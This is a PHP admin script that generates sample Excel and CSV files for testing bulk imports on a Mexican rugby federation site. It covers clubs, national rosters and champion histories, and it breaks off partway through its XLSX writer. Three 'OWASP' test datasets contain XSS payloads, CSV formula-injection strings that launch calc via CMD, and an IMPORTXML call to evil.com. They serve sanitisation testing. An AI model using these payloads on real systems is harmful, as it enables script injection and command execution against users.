<?php
// admin/generar_excel_pruebas.php (Generador de libros .xlsx y .csv de prueba — eliminar antes de producción)
require_once __DIR__ . '/config/seguridad.php';
exigir_sesion_admin();
require_once __DIR__ . '/config/db.php';

if (!function_exists('e')) {
    function e($string): string {
        return htmlspecialchars((string)$string, ENT_QUOTES | ENT_SUBSTITUTE | ENT_HTML5, 'UTF-8');
    }
}

$columnas_clubes = [
    'Nombre del Club',
    'Siglas',
    'Grupo de Edad',
    'División / Rama',
    'Categoría Pública',
    'Estado',
    'Sede y Horarios',
    'Nombre Contacto',
    'Correo Electrónico',
    'Teléfono',
    'Facebook',
    'Instagram',
    'URL SportsPlus (Opcional)',
    'Latitud',
    'Longitud'
];

$datasets = [
    // =========================================================
    // 0. DIRECTORIO DE CLUBES (2 REGISTROS + PAR COMPLETO)
    // =========================================================
    'clubes_dos_registros' => [
        'grupo'    => 'clubes',
        'badge_cl' => 'text-bg-success',
        'titulo'   => 'Clubes — Prueba Rápida (2 Registros)',
        'destino'  => 'Clubes → Registrar Club → Botón Masivo',
        'archivo'  => 'prueba_clubes_2_registros',
        'columnas' => $columnas_clubes,
        'filas'    => [
            [
                'Guerreros Xochimilco RC', 'GXR', 'Mayor', 'Varonil / Femenil', 'Mayor Varonil / Femenil',
                'Ciudad de México', 'Mar y Jue: 20:00 hrs. Deportivo Xochimilco', 'Carlos Mendoza',
                'contacto@guerrerosxochimilco.mx', '+52 55 4123 8900',
                'https://www.facebook.com/guerrerosxochimilco', 'https://www.instagram.com/guerrerosxochimilco',
                'https://fmru.playsports.plus/team/92457', '19.2965000', '-99.0934000'
            ],
            [
                'Valquirias Occidente RC', 'VAL', 'Mayor', 'Femenil', 'Mayor Femenil',
                'Jalisco', 'Lun y Mié: 19:30 hrs. Unidad Deportiva Revolución', 'Mariana Solís',
                'valquirias@rugbyjalisco.mx', '33 9876 5432',
                '', '',
                'https://fmru.playsports.plus/team/94345', '20.6915000', '-103.3752000'
            ],
        ]
    ],
    'clubes_completo_con_todo' => [
        'grupo'    => 'clubes',
        'badge_cl' => 'text-bg-success',
        'titulo'   => 'Clubes — Lote Completo A (10 Equipos con GPS, Redes y SportsPlus)',
        'destino'  => 'Clubes → Registrar Club → Botón Masivo',
        'archivo'  => 'prueba_clubes_completo_con_gps_y_redes',
        'columnas' => $columnas_clubes,
        'filas'    => [
            [
                'Águilas del Pedregal RC', 'APR', 'Mayor', 'Varonil / Femenil', 'Mayor Varonil / Femenil',
                'Ciudad de México', 'Mar y Jue: 20:30 hrs. Campo Perisur', 'Alejandro Vega',
                'aguilas@pedregalrugby.mx', '55 2345 6789',
                'https://www.facebook.com/aguilaspedregalrc', 'https://www.instagram.com/aguilaspedregalrc',
                'https://fmru.playsports.plus/team/92457', '19.3041000', '-99.1898000'
            ],
            [
                'Centauros Monterrey RC', 'CEN', 'Mayor', 'Varonil', 'Mayor Varonil',
                'Nuevo León', 'Lun y Mié: 21:00 hrs. Parque Niños Héroes', 'Rodrigo Garza',
                'info@centaurosmty.mx', '81 8765 4321',
                'https://www.facebook.com/centaurosmty', 'https://www.instagram.com/centaurosmty',
                'https://fmru.playsports.plus/team/92486', '25.7161000', '-100.3119000'
            ],
            [
                'Minerva Rugby Guadalajara', 'MIN', 'Mayor', 'Femenil', 'Mayor Femenil',
                'Jalisco', 'Mar y Jue: 19:30 hrs. Polideportivo CODE', 'Sofía Castellanos',
                'minerva@rugbygdl.mx', '33 3456 7812',
                'https://www.facebook.com/minervarugbygdl', 'https://www.instagram.com/minervarugbygdl',
                'https://fmru.playsports.plus/team/94345', '20.6934000', '-103.3533000'
            ],
            [
                'Bucaneros Veracruz RC', 'BUC', 'Todas las Edades', 'Mixto', 'Todas las Edades',
                'Veracruz', 'Mié y Vie: 19:00 hrs. Unidad Deportiva Boca del Río', 'Fernando Tejeda',
                'bucaneros@rugbyveracruz.mx', '229 145 7890',
                'https://www.facebook.com/bucanerosveracruz', 'https://www.instagram.com/bucanerosveracruz',
                'https://fmru.playsports.plus/team/92457', '19.1422000', '-96.1058000'
            ],
            [
                'Halcones Querétaro RC', 'HAL', 'Juvenil', 'Varonil / Femenil', 'Juvenil Varonil / Femenil',
                'Querétaro', 'Sáb: 09:30 hrs. Parque Querétaro 2000', 'Patricia Ríos',
                'halcones@qrorugby.mx', '442 231 9087',
                'https://www.facebook.com/halconesqro', 'https://www.instagram.com/halconesqro',
                'https://fmru.playsports.plus/team/92486', '20.6194000', '-100.3986000'
            ],
            [
                'Mayas Mérida Rugby', 'MAY', 'Mayor', 'Varonil', 'Mayor Varonil',
                'Yucatán', 'Mar y Jue: 20:00 hrs. Complejo Deportivo Kukulcán', 'Jorge Pech',
                'contacto@mayasrugby.mx', '999 312 4567',
                'https://www.facebook.com/mayasmeridarugby', 'https://www.instagram.com/mayasmeridarugby',
                'https://fmru.playsports.plus/team/92457', '20.9497000', '-89.5892000'
            ],
            [
                'Ángeles Puebla Rugby', 'ANG', 'Universitario', 'Varonil / Femenil', 'Universitario Varonil / Femenil',
                'Puebla', 'Lun, Mié y Vie: 17:00 hrs. Campo San Andrés Cholula', 'Daniela Morales',
                'angeles@pueblarugby.mx', '222 456 1230',
                'https://www.facebook.com/angelespueblarugby', 'https://www.instagram.com/angelespueblarugby',
                'https://fmru.playsports.plus/team/94345', '19.0558000', '-98.2991000'
            ],
            [
                'Corsarios Cancún RC', 'COR', 'Mayor', 'Varonil / Femenil', 'Mayor Varonil / Femenil',
                'Quintana Roo', 'Mar y Jue: 20:00 hrs. Cancha Kabah', 'Sebastián Alarcón',
                'corsarios@cancunrugby.mx', '998 234 5601',
                'https://www.facebook.com/corsarioscancun', 'https://www.instagram.com/corsarioscancun',
                'https://fmru.playsports.plus/team/92457', '21.1449000', '-86.8407000'
            ],
            [
                'Mineros Guanajuato RC', 'MGT', 'Mayor / Juvenil', 'Varonil', 'Mayor / Juvenil Varonil',
                'Guanajuato', 'Mar y Jue: 19:30 hrs. Unidad Deportiva Torres Landa', 'Héctor Luna',
                'mineros@gtorugby.mx', '473 118 9023',
                'https://www.facebook.com/minerosgtorugby', 'https://www.instagram.com/minerosgtorugby',
                'https://fmru.playsports.plus/team/92486', '21.0031000', '-101.2530000'
            ],
            [
                ' Lobos del Desierto Sonora', 'LDS', 'Mayor', 'Varonil / Femenil', 'Mayor Varonil / Femenil',
                'Sonora', 'Mar y Jue: 20:30 hrs. Estadio Héroe de Nacozari', 'Arturo Valenzuela',
                'lobos@sonorarugby.mx', '662 298 4411',
                'https://www.facebook.com/lobossonorarugby', 'https://www.instagram.com/lobossonorarugby',
                'https://fmru.playsports.plus/team/92457', '29.0992000', '-110.9961000'
            ],
        ]
    ],
    'clubes_completo_opcionales' => [
        'grupo'    => 'clubes',
        'badge_cl' => 'text-bg-info',
        'titulo'   => 'Clubes — Lote Completo B (10 Equipos sin GPS ni Redes / Campos Opcionales)',
        'destino'  => 'Clubes → Registrar Club → Botón Masivo (Valida celdas vacías)',
        'archivo'  => 'prueba_clubes_completo_sin_gps_ni_redes',
        'columnas' => $columnas_clubes,
        'filas'    => [
            [
                'Potros Toluca Rugby', 'PTR', 'Universitario', 'Varonil', 'Universitario Varonil',
                'Edomex', 'Lun y Mié: 16:00 hrs. Ciudad Universitaria Toluca', 'Luis Alberto Gómez',
                'potros@tolucarugby.mx', '', '', '', '', '', ''
            ],
            [
                'Cardenales Bajío RC', 'CAR', 'Mayor', 'Femenil', 'Mayor Femenil',
                'Aguascalientes', 'Mar y Jue: 20:00 hrs. Ciudad Deportiva', '',
                'cardenales@agsrugby.mx', '449 123 7788', '', '', 'https://fmru.playsports.plus/team/94345', '', ''
            ],
            [
                'Cachorros Coyoacán Rugby', 'CCR', 'Infantil / Juvenil', 'Mixto', 'Infantil / Juvenil',
                'CDMX', 'Sáb: 09:00 hrs. Viveros de Coyoacán', 'Elena Martínez',
                '', '55 6789 0123', '', '', '', '', ''
            ],
            [
                'Bravos Chihuahua RC', 'BRA', 'Mayor', 'Varonil', 'Mayor Varonil',
                'Chihuahua', 'Mar y Jue: 20:00 hrs. Deportiva Sur', 'Ricardo Terrazas',
                'bravos@chihuahuarugby.mx', '', '', '', '', '', ''
            ],
            [
                'Garzas Hidalgo Rugby', 'GAR', 'Universitario', 'Varonil / Femenil', 'Universitario Varonil / Femenil',
                'Hidalgo', 'Mié y Vie: 17:30 hrs. Villa Deportiva Pachuca', '',
                'garzas@hidalgorugby.mx', '', '', '', '', '', ''
            ],
            [
                'Venados Mazatlán RC', 'VEN', 'Mayor', 'Varonil', 'Mayor Varonil',
                'Sinaloa', 'Mar y Jue: 19:30 hrs. Unidad Benito Juárez', 'Óscar Lizárraga',
                '', '669 145 3322', 'https://www.facebook.com/venadosmazatlanrc', '', '', '', ''
            ],
            [
                'Guerreros Zapotecas RC', 'ZAP', 'Todas las Edades', 'Mixto', 'Todas las Edades',
                'Oaxaca', 'Sáb: 10:00 hrs. Polideportivo Venustiano Carranza', 'Mateo Aquino',
                'zapotecas@oaxacarugby.mx', '', '', '', '', '', ''
            ],
            [
                ' Tuneros San Luis RC', 'TUN', 'Mayor', 'Varonil / Femenil', 'Mayor Varonil / Femenil',
                'SLP', 'Mar y Jue: 20:00 hrs. Parque Tangamanga I', 'Claudia Torres',
                'tuneros@slprugby.mx', '444 812 9034', '', '', '', '', ''
            ],
            [
                'Titanes Regios Juvenil', 'TRJ', 'Juvenil', 'Varonil', 'Juvenil Varonil',
                'NL', 'Sáb: 08:30 hrs. Cancha San Pedro', '',
                '', '', '', '', 'https://fmru.playsports.plus/team/92457', '', ''
            ],
            [
                ' Correcaminos Querétaro', 'CRQ', 'Infantil', 'Mixto', 'Infantil',
                'Qro', 'Dom: 09:00 hrs. Unidad Deportiva El Pueblito', 'Gabriela Nava',
                'correcaminos@qrorugby.mx', '', '', '', '', '', ''
            ],
        ]
    ],

    // =========================================================
    // 1. NUESTRAS SERPIENTES (XV Y 7S — FEMENIL Y VARONIL)
    // =========================================================
    'nuestras_serpientes_femenil_xv' => [
        'grupo'    => 'nuestras_serpientes',
        'badge_cl' => 'text-bg-success',
        'titulo'   => 'Nuestras Serpientes XV — Femenil',
        'destino'  => 'Serpientes → Femenil → Tabla Nuestras Serpientes XV',
        'archivo'  => 'prueba_nuestras_serpientes_femenil_xv',
        'columnas' => ['Número', 'Nombre Completo', 'Ciudad', 'Club'],
        'filas'    => [
            ['1',  'Isabela González Mendoza',   'Ciudad de México', 'Pumas UNAM'],
            ['2',  'Tamara Raya Cano',           'Guadalajara',      'Lobos Occidente'],
            ['3',  'Karina Landeros Torres',     'Ciudad de México', 'Black Thunder RC'],
            ['4',  'Verónica Estrada Núñez',     'Guanajuato',       'Abejas Guanajuato'],
            ['5',  'Cristina Uribe Ramírez',     'Ciudad de México', 'Templarios RC'],
            ['6',  'Mariana Gómez Sánchez',      'Guadalajara',      'ITESO Rugby'],
            ['7',  'Sofía Alarcón Paredes',      'Cancún',           'Tiburones Cancún'],
            ['8',  'Valeria Domínguez Cruz',     'Ciudad de México', 'Legión Cuervos'],
            ['9',  'Andrea Morales Peña',        'Monterrey',        'Cumiyais Monterrey'],
            ['10', 'Fernanda Vázquez Ríos',      'Querétaro',        'Roosters Querétaro'],
            ['11', 'Paulina Herrera Aguilar',    'Puebla',           'Quetzales RC'],
            ['12', 'Daniela Ortega Salazar',     'Ciudad de México', 'Pumas UNAM'],
            ['13', 'Camila Navarro Delgado',     'Guadalajara',      'Lobos Occidente'],
            ['14', 'Lucía Castellanos Vega',     'Estado de México', 'Wallabies RC'],
            ['15', 'Alejandra Cortés Serrano',   'Ciudad de México', 'Black Thunder RC'],
            ['16', 'Gabriela Juárez Fuentes',    'Mérida',           'Gladiadores del Sur'],
            ['17', 'Natalia Campos Romero',      'Aguascalientes',   'Ocelotes Aguascalientes'],
            ['18', 'Ximena Ibarra Lozano',       'Ciudad de México', 'Templarios RC'],
        ]
    ],
    'nuestras_serpientes_femenil_7s' => [
        'grupo'    => 'nuestras_serpientes',
        'badge_cl' => 'text-bg-danger',
        'titulo'   => 'Nuestras Serpientes 7s — Femenil',
        'destino'  => 'Serpientes → Femenil → Tabla Nuestras Serpientes 7s',
        'archivo'  => 'prueba_nuestras_serpientes_femenil_7s',
        'columnas' => ['Número', 'Nombre Completo', 'Ciudad', 'Club'],
        'filas'    => [
            ['1',  'Verónica Estrada Núñez',     'Guanajuato',       'Abejas Guanajuato'],
            ['2',  'Cristina Uribe Ramírez',     'Ciudad de México', 'Templarios RC'],
            ['3',  'Mariana Gómez Sánchez',      'Guadalajara',      'ITESO Rugby'],
            ['4',  'Renata Esquivel Bravo',      'Ciudad de México', 'Pumas UNAM'],
            ['5',  'Zoe Tuvu Palacios',          'Cancún',           'Tiburones Cancún'],
            ['6',  'Michelle Farah Ochoa',       'Ciudad de México', 'Black Thunder RC'],
            ['7',  'Ana Paula Treviño Garza',    'Monterrey',        'Borregos MTY'],
            ['8',  'María José Paredes León',    'Querétaro',        'Roosters Querétaro'],
            ['9',  'Jimena Villalobos Cruz',     'Guadalajara',      'Lobos Occidente'],
            ['10', 'Regina Santamaría Flores',   'Puebla',           'Borregos Puebla'],
            ['11', 'Elena Carrillo Bautista',    'Tijuana',          'Cimarrones UABC'],
            ['12', 'Montserrat Reyes Ávila',     'Ciudad de México', 'Legión Cuervos'],
            ['13', 'Abril Pacheco Domínguez',    'Estado de México', 'Jaguares FES'],
            ['14', 'Claudia Montalvo Ruiz',      'Saltillo',         'Saltillo RC'],
            ['15', 'Estefanía Rosales Guzmán',   'Ciudad de México', 'Coyotes Coyoacán'],
        ]
    ],
    'nuestras_serpientes_varonil_xv' => [
        'grupo'    => 'nuestras_serpientes',
        'badge_cl' => 'text-bg-success',
        'titulo'   => 'Nuestras Serpientes XV — Varonil',
        'destino'  => 'Serpientes → Varonil → Tabla Nuestras Serpientes XV',
        'archivo'  => 'prueba_nuestras_serpientes_varonil_xv',
        'columnas' => ['Número', 'Nombre Completo', 'Ciudad', 'Club'],
        'filas'    => [
            ['1',  'Brandant Cruz Morales',      'Ciudad de México', 'Black Thunder RC'],
            ['2',  'Gastón Ghilardi Fernández',  'Ciudad de México', 'Wallabies RC'],
            ['3',  'Mauricio Ríos Velázquez',    'Ciudad de México', 'Black Thunder RC'],
            ['4',  'Alejandro Chávez Ortega',    'Ciudad de México', 'Tazmania RC'],
            ['5',  'Sebastián Díaz Contreras',   'Estado de México', 'Wallabies RC'],
            ['6',  'Roberto Calderón Garza',     'Monterrey',        'Cumiyais Monterrey'],
            ['7',  'Rodrigo Méndez Figueroa',    'Guadalajara',      'Lobos Occidente'],
            ['8',  'Daniel Hernández Pech',      'Cancún',           'Hammerheads Cancún'],
            ['9',  'Moisés Hernández Luna',      'Guanajuato',       'Abejas Guanajuato'],
            ['10', 'Antonio Magallanes Silva',   'Ciudad de México', 'Tazmania RC'],
            ['11', 'Edouard Peret Laurent',      'Ciudad de México', 'Templarios RC'],
            ['12', 'Erik Castillo Ramírez',      'Guadalajara',      'Rhinos RC'],
            ['13', 'Diego Armando Soto Vega',    'Monterrey',        'Titanes MTY'],
            ['14', 'Emiliano Paredes Juárez',    'Puebla',           'Quetzales RC'],
            ['15', 'Carlos Alberto Nava Pérez',  'Ciudad de México', 'Pumas UNAM'],
            ['16', 'Héctor Manuel Rangel León',  'Querétaro',        'Roosters Querétaro'],
            ['17', 'Luis Fernando Tapia Gil',    'Colima',           'Jaguares Colima'],
            ['18', 'Andrés Felipe Lozano Cruz',  'Tijuana',          'Cimarrones UABC'],
        ]
    ],
    'nuestras_serpientes_varonil_7s' => [
        'grupo'    => 'nuestras_serpientes',
        'badge_cl' => 'text-bg-danger',
        'titulo'   => 'Nuestras Serpientes 7s — Varonil',
        'destino'  => 'Serpientes → Varonil → Tabla Nuestras Serpientes 7s',
        'archivo'  => 'prueba_nuestras_serpientes_varonil_7s',
        'columnas' => ['Número', 'Nombre Completo', 'Ciudad', 'Club'],
        'filas'    => [
            ['1',  'Roberto Calderón Garza',     'Monterrey',        'Cumiyais Monterrey'],
            ['2',  'Rodrigo Méndez Figueroa',    'Guadalajara',      'Lobos Occidente'],
            ['3',  'Daniel Hernández Pech',      'Cancún',           'Hammerheads Cancún'],
            ['4',  'Patricio Villaseñor Mora',   'Ciudad de México', 'Black Thunder RC'],
            ['5',  'Santiago Herrera Quintero',  'Estado de México', 'Wallabies RC'],
            ['6',  'Mateo Domínguez Aguilar',    'Guadalajara',      'ITESO Rugby'],
            ['7',  'Nicolás Esquivel Pardo',     'Ciudad de México', 'Pumas UNAM'],
            ['8',  'Iker Santoyo Maldonado',     'Puebla',           'Borregos Puebla'],
            ['9',  'Braulio Carrillo Mejía',     'Monterrey',        'Borregos MTY'],
            ['10', 'Leonardo Camacho Ortiz',     'Ciudad de México', 'Coyotes Coyoacán'],
            ['11', 'Javier Eduardo Solís Lara',  'Mérida',           'Gladiadores del Sur'],
            ['12', 'Arturo Benítez Cárdenas',    'Saltillo',         'Saltillo RC'],
            ['13', 'Óscar Gabriel Luna Trejo',   'Guanajuato',       'Celaya RC'],
            ['14', 'Rafael Montoya Chávez',      'Cancún',           'Tiburones Cancún'],
            ['15', 'César Augusto Mejía Ruiz',   'Aguascalientes',   'Ocelotes Aguascalientes'],
        ]
    ],

    // =========================================================
    // 2. ÚLTIMAS PARTICIPACIONES (SERPIENTES)
    // =========================================================
    'serpientes_femenil' => [
        'grupo'    => 'participaciones',
        'badge_cl' => 'text-bg-dark',
        'titulo'   => 'Últimas Participaciones — Serpientes Femenil',
        'destino'  => 'Serpientes → Femenil → Últimas Participaciones',
        'archivo'  => 'prueba_participaciones_serpientes_femenil',
        'columnas' => ['Año / Fecha', 'Torneo / Competencia', 'Sede / País', 'Resultado / Posición'],
        'filas'    => [
            ['Noviembre 2025', 'RAN Rugby Championship Femenil', 'Ciudad de México, México', 'Campeonas (1° Lugar)'],
            ['Julio 2025', 'Americas Rugby Trophy', 'Kingston, Jamaica', 'Subcampeonas (2° Lugar)'],
            ['Octubre 2024', 'Test Match Internacional vs Trinidad y Tobago', 'Puerto España, Trinidad y Tobago', 'Victoria 34 - 12'],
            ['Junio 2024', 'Torneo Sudamericano Invitacional', 'Medellín, Colombia', '3° Lugar (Bronce)'],
            ['Noviembre 2023', 'Juegos Panamericanos Clasificatorio', 'Lima, Perú', 'Participación Oficial'],
        ]
    ],
    'serpientes_varonil' => [
        'grupo'    => 'participaciones',
        'badge_cl' => 'text-bg-dark',
        'titulo'   => 'Últimas Participaciones — Serpientes Varonil',
        'destino'  => 'Serpientes → Varonil → Últimas Participaciones',
        'archivo'  => 'prueba_participaciones_serpientes_varonil',
        'columnas' => ['Año / Fecha', 'Torneo / Competencia', 'Sede / País', 'Resultado / Posición'],
        'filas'    => [
            ['Noviembre 2025', 'RAN Rugby XVs Championship', 'Ciudad de México, México', 'Campeón (1° Lugar)'],
            ['Agosto 2025', 'Test Match Oficial vs Islas Caimán', 'George Town, Islas Caimán', 'Victoria 45 - 14'],
            ['Mayo 2025', 'Americas North Cup', 'Miami, Estados Unidos', 'Subcampeón (2° Lugar)'],
            ['Octubre 2024', 'Test Match Internacional vs Colombia', 'Medellín, Colombia', 'Participación Oficial'],
            ['Julio 2024', 'Torneo Tres Naciones RAN', 'Bridgetown, Barbados', '3° Lugar'],
        ]
    ],

    // =========================================================
    // 3. COMPETENCIAS (HISTÓRICO CAMPEONES XVS)
    // =========================================================
    'xvs_varonil' => [
        'grupo'    => 'competencias',
        'badge_cl' => 'text-bg-primary',
        'titulo'   => 'Histórico Campeones — XVs Varonil',
        'destino'  => 'Competencias → Pestaña XVs Varonil',
        'archivo'  => 'prueba_historico_xvs_varonil',
        'columnas' => ['Temporada', 'Campeón (1er Lugar)', 'Subcampeón (2do Lugar)'],
        'filas'    => [
            ['2024 - 2025', 'Black Thunder RC', 'Wallabies RC'],
            ['2023 - 2024', 'Tazmania RC', 'Black Thunder RC'],
            ['2022 - 2023', 'Wallabies RC', 'Pumas UNAM'],
            ['2021 - 2022', 'Black Thunder RC', 'Cumiyais Monterrey'],
            ['2019 - 2020', 'Tazmania RC', 'Lobos Occidente'],
            ['2018 - 2019', 'Hammerheads Cancún', 'Templarios RC'],
        ]
    ],
    'xvs_femenil' => [
        'grupo'    => 'competencias',
        'badge_cl' => 'text-bg-primary',
        'titulo'   => 'Histórico Campeonas — XVs Femenil',
        'destino'  => 'Competencias → Pestaña XVs Femenil',
        'archivo'  => 'prueba_historico_xvs_femenil',
        'columnas' => ['Temporada', 'Campeón (1er Lugar)', 'Subcampeón (2do Lugar)'],
        'filas'    => [
            ['2024 - 2025', 'Pumas UNAM', 'Black Thunder RC'],
            ['2023 - 2024', 'Lobos Occidente', 'Legión Cuervos'],
            ['2022 - 2023', 'Pumas UNAM', 'Abejas Guanajuato'],
            ['2021 - 2022', 'Black Thunder RC', 'Tiburones Cancún'],
            ['2019 - 2020', 'Pumas UNAM', 'Templarios RC'],
            ['2018 - 2019', 'ITESO Rugby', 'Pumas UNAM'],
        ]
    ],
    'gameon' => [
        'grupo'    => 'competencias',
        'badge_cl' => 'text-bg-primary',
        'titulo'   => 'Histórico Campeones — Game On (3 columnas)',
        'destino'  => 'Competencias → Pestaña Game On',
        'archivo'  => 'prueba_historico_game_on',
        'columnas' => ['Temporada', 'Campeón (1er Lugar)', 'Subcampeón (2do Lugar)'],
        'filas'    => [
            ['2025 - 2026', 'Coyotes Coyoacán', 'Quetzales RC'],
            ['2024 - 2025', 'Jaguares Colima', 'Roosters Querétaro'],
            ['2023 - 2024', 'Celaya RC', 'Ocelotes Aguascalientes'],
        ]
    ],
    'rugby7s' => [
        'grupo'    => 'competencias',
        'badge_cl' => 'text-bg-primary',
        'titulo'   => 'Histórico Campeones — Rugby 7s (3 columnas)',
        'destino'  => 'Competencias → Pestaña Rugby 7s',
        'archivo'  => 'prueba_historico_rugby_7s',
        'columnas' => ['Temporada', 'Campeón (1er Lugar)', 'Subcampeón (2do Lugar)'],
        'filas'    => [
            ['2024 - 2025', 'Black Thunder RC', 'Wallabies RC'],
            ['2023 - 2024', 'Pumas UNAM', 'Lobos Occidente'],
            ['2022 - 2023', 'Hammerheads Cancún', 'Tazmania RC'],
        ]
    ],

    // =========================================================
    // 4. AUDITORÍA DE CIBERSEGURIDAD OWASP
    // =========================================================
    'auditoria_owasp_clubes' => [
        'grupo'    => 'owasp',
        'badge_cl' => 'text-bg-warning',
        'titulo'   => 'Prueba OWASP — Clubes (XSS + Fórmulas + Longitud Negativa)',
        'destino'  => 'Clubes → Registrar Club → Botón Masivo (Valida sanitización)',
        'archivo'  => 'prueba_owasp_clubes_fmru',
        'columnas' => $columnas_clubes,
        'filas'    => [
            [
                '<script>alert(1)</script> Centinelas del Sur', '=SUM(1,2)CDS', 'Mayor', 'Varonil', '',
                'Ciudad de México', '+CMD|\' /C calc\'!A0 Campo Sur 20:00 hrs', '<img src=x onerror=alert(1)> Iván Ruiz',
                'centinelas@rugby.mx', '55 1122 3344', '', '',
                'https://fmru.playsports.plus/team/92457', '19.3105000', '-99.1412000'
            ],
            [
                '@IMPORTXML("http://evil.com") Dragones Bajío', 'DRB', 'Universitario', 'Femenil', '',
                'Guanajuato', '-riesgo Unidad Deportiva 18:00 hrs', 'Laura Méndez',
                '', '', '', '', '', '', ''
            ],
            ['', '', '', '', '', '', '', '', '', '', '', '', '', '', ''], // Fila vacía ignorada automáticamente
        ]
    ],
    'auditoria_owasp_serpientes' => [
        'grupo'    => 'owasp',
        'badge_cl' => 'text-bg-warning',
        'titulo'   => 'Prueba OWASP — Nuestras Serpientes (XSS + Fórmulas + Filas vacías)',
        'destino'  => 'Serpientes → Cualquier tabla XV o 7s (valida limpieza OWASP)',
        'archivo'  => 'prueba_owasp_nuestras_serpientes',
        'columnas' => ['Número', 'Nombre Completo', 'Ciudad', 'Club'],
        'filas'    => [
            ['1.0', '<script>alert(1)</script> Ana Torres', '=CMD|\' /C calc\'!A0 CDMX', '+SUM(1,2) Pumas UNAM'],
            ['2',   '<img src=x onerror=alert(1)> Luis Pérez', '@IMPORTXML("http://evil.com") Monterrey', '-exec Black Thunder RC'],
            ['3',   'Sofía Méndez (Registro limpio)', 'Guadalajara', 'Lobos Occidente'],
            ['4',   '', '', ''],
            ['5',   '', '', ''],
        ]
    ],
    'auditoria_owasp' => [
        'grupo'    => 'owasp',
        'badge_cl' => 'text-bg-warning',
        'titulo'   => 'Prueba OWASP — Competencias (Fórmulas + XSS + Columna #)',
        'destino'  => 'Competencias → XVs Varonil o Femenil',
        'archivo'  => 'prueba_seguridad_owasp_competencias',
        'columnas' => ['#', 'Temporada', 'Campeón (1er Lugar)', 'Subcampeón (2do Lugar)', 'Jugador Destacado (MVP)'],
        'filas'    => [
            ['1', '2025 - 2026', '=SUM(10,20) Black Thunder RC', '+cmd|\' /C calc\'!A0 Wallabies', '<script>alert(1)</script> Juan Pérez'],
            ['2', '2024 - 2025', '@IMPORTXML("http://evil.com") Pumas UNAM', '-riesgo Templarios RC', '<img src=x onerror=alert(1)> Carlos Ruiz'],
        ]
    ]
];

/**
 * Convierte un índice numérico base 0 (0 -> A, 14 -> O, 26 -> AA) a referencia de columna Excel.
 */
function indice_a_columna_xlsx(int $index): string {
    $letra = '';
    $n = $index;
    while ($n >= 0) {
        $letra = chr(($n % 26) + 65) . $letra;
        $n = intdiv($n, 26) - 1;
    }
    return $letra;
}

/**
 * Empaqueta archivos XML en un contenedor ZIP binario válido (.xlsx) con o sin ZipArchive.
 */
function construir_binario_xlsx(array $entradas_xml): string {
    if (class_exists('ZipArchive')) {
        $tmpFile = tempnam(sys_get_temp_dir(), 'xlsx_');
        if ($tmpFile !== false) {
            $zip = new ZipArchive();
            if ($zip->open($tmpFile, ZipArchive::OVERWRITE) === true) {
                foreach ($entradas_xml as $ruta => $contenido) {
                    $zip->addFromString($ruta, $contenido);
                }
                $zip->close();
                $bin = (string)file_get_contents($tmpFile);
                @unlink($tmpFile);
                return $bin;
            }
            @unlink($tmpFile);
        }
    }

    $cuerpo = '';
    $directorioCentral = '';
    $offset = 0;
    $total = count($entradas_xml);
    $dosDate = (46 << 9) | (12 << 5) | 2;

    foreach ($entradas_xml as $nombre => $datos) {
        $uncompLen = strlen($datos);
        $crc       = crc32($datos);
        $compDatos = (string)gzdeflate($datos, 6);
        $compLen   = strlen($compDatos);
        $nameLen   = strlen($nombre);

        $localHeader = pack('VvvvvvVVVvv', 0x04034b50, 20, 0, 8, 0, $dosDate, $crc, $compLen, $uncompLen, $nameLen, 0) . $nombre;
        $cuerpo .= $localHeader . $compDatos;

        $directorioCentral .= pack('VvvvvvvVVVvvvvvVV', 0x02014b50, 20, 20, 0, 8, 0, $dosDate, $crc, $compLen, $uncompLen, $nameLen, 0, 0, 0, 0, 32, $offset) . $nombre;
        $offset += strlen($localHeader) + $compLen;
    }

    $eocd = pack('VvvvvVVv', 0x06054b50, 0, 0, $total, $total, strlen($directorioCentral), strlen($cuerpo), 0);
    return $cuerpo . $directorioCentral . $eocd;
}

/**
 * Construye un libro Microsoft Excel OpenXML (.xlsx) genuino con cadenas compartidas UTF-8.
 */
function generar_libro_xlsx(array $columnas, array $filas): string {
    $todasLasFilas = array_merge([$columnas], $filas);
    $sharedStrings = [];
    $mapaStrings   = [];
    $xmlFilas      = '';

    foreach ($todasLasFilas as $rIdx => $fila) {
        $numFila = $rIdx + 1;
        $xmlFilas .= '<row r="' . $numFila . '">';
        foreach (array_values($fila) as $cIdx => $valor) {
            $texto = (string)$valor;
            if (!isset($mapaStrings[$texto])) {
                $mapaStrings[$texto] = count($sharedStrings);
                $sharedStrings[] = $texto;
            }
            $sId = $mapaStrings[$texto];
            $letraCol = indice_a_columna_xlsx($cIdx);
            $xmlFilas .= '<c r="' . $letraCol . $numFila . '" t="s"><v>' . $sId . '</v></c>';
        }
        $xmlFilas .= '</row>';
    }

    $totalStrings = count($sharedStrings);
    $xmlItemsSst = '';
    foreach ($sharedStrings as $str) {
        $escapado = htmlspecialchars($str, ENT_XML1 | ENT_QUOTES, 'UTF-8');
        $xmlItemsSst .= '<si><t xml:space="preserve">' . $escapado . '</t></si>';
    }

    $archivos = [
        '[Content_Types].xml' => '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
            . '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            . '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            . '<Default Extension="xml" ContentType="application/xml"/>'
            . '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
            . '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
            . '<Override PartName="/xl/sharedStrings.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sharedStrings+xml"/>'
            . '</Types>',
        '_rels/.rels' => '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
            . '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            . '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
            . '</Relationships>',
        'xl/workbook.xml' => '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
            . '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            . '<sheets><sheet name="Hoja1" sheetId="1" r:id="rId1"/></sheets>'
            . '</workbook>',
        'xl/_rels/workbook.xml.rels' => '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
            . '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
